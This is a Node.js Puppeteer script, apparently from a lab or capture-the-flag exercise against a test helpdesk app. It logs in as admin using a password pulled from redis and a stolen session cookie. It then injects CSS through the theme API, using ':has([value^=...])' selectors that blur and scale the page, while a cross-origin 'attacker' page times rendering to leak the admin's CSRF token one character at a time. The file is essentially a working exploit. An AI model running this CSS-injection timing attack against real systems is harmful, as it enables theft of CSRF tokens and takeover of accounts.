const fs = require('fs');
const http = require('http');
const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');
const HELPDESK = 'http://helpdesk.tessera.test';
const sid = fs.readFileSync('/tmp/olt-local-cookies.txt', 'utf8').split('\n').find(x => x.includes('tessera_sid')).split('\t').pop();
const token = fs.readFileSync('/tmp/olt-local-settings.html', 'utf8').match(/<code class="token">([^<]+)/)[1];
const password = require('child_process').execFileSync('redis-cli', ['get', 'bootstrap:admin_password'], { encoding: 'utf8' }).trim();
function setTheme(value) { return new Promise((resolve, reject) => { const r = http.request(HELPDESK + '/api/v1/theme', { method: 'PUT', headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json' } }, res => { res.resume(); res.on('end', resolve); }); r.on('error', reject); r.end(JSON.stringify({ primary: value })); }); }
(async () => {
  const browser = await puppeteer.launch({ executablePath: '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox', '--disable-gpu', '--disable-dev-shm-usage'] });
  const admin = await browser.newPage(); await admin.goto(HELPDESK + '/login');
  await admin.type('input[name=username]', 'admin'); await admin.type('input[name=password]', password);
  await Promise.all([admin.waitForNavigation(), admin.click('button[type=submit]')]);
  const csrf = await admin.$eval('meta[name=csrf-token]', e => e.content);
  await admin.setCookie({ name: 'tessera_sid', value: sid, domain: '.tessera.test', path: '/theme.css', url: 'http://files.tessera.test:8081/' });
  const attacker = await browser.newPage(); await attacker.goto('http://files.tessera.test:8081/');
  async function run(guess) {
    await setTheme(`red;&:has([value^="${guess}"]){filter:blur(1000px);transform:scale(1000);`);
    const result = await attacker.evaluate(async url => {
      const target = window.open(url, 'target');
      const deltas = []; let last = performance.now();
      const start = last;
      const timer = setInterval(() => { const now = performance.now(); deltas.push(Math.round(now - last)); last = now; }, 50);
      await new Promise(r => setTimeout(r, 2000));
      clearInterval(timer); target.close();
      return { elapsed: Math.round(performance.now() - start), deltas };
    }, HELPDESK + '/settings');
    console.log('GUESS', guess, result);
  }
  await run(csrf[0]);
  await run('~');
  await browser.close();
})();
